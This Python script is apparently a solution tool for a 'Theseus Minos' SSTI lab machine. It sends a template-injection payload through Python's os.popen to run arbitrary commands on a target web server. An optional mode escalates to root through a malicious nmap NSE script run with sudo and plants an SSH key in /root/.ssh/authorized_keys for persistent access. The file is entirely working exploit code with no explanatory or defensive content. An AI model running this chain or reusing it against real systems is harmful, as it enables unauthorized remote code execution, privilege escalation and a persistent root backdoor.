#!/usr/bin/env python3
"""Execute a command through the authorized Theseus Minos SSTI lab."""

import base64
import json
import pathlib
import shlex
import sys

import requests


def main() -> None:
    if len(sys.argv) < 3:
        raise SystemExit("usage: minos_ssti.py IP COMMAND | IP --install-root-key PUBKEY")
    ip = sys.argv[1]
    if sys.argv[2] == "--install-root-key":
        if len(sys.argv) != 4:
            raise SystemExit("usage: minos_ssti.py IP --install-root-key PUBKEY")
        encoded = base64.b64encode(pathlib.Path(sys.argv[3]).read_bytes()).decode()
        root_command = (
            "mkdir -p /root/.ssh; echo " + encoded
            + " | base64 -d >> /root/.ssh/authorized_keys; "
            + "chmod 600 /root/.ssh/authorized_keys"
        )
        lua = "os.execute(" + json.dumps(root_command) + ")"
        command = (
            "printf %s " + shlex.quote(lua) + " > /tmp/theseus-root-key.nse; "
            "sudo /usr/bin/nmap --script /tmp/theseus-root-key.nse 2>&1"
        )
    elif len(sys.argv) == 3:
        command = sys.argv[2]
    else:
        raise SystemExit("usage: minos_ssti.py IP COMMAND")

    payload = (
        '{{request.application.__globals__.__builtins__.__import__("os").popen('
        + repr(command) + ').read()}}'
    )
    session = requests.Session()
    session.trust_env = False
    response = session.get(f"http://{ip}:8080/", params={"key": payload}, timeout=20)
    response.raise_for_status()
    print(response.text)


if __name__ == "__main__":
    main()
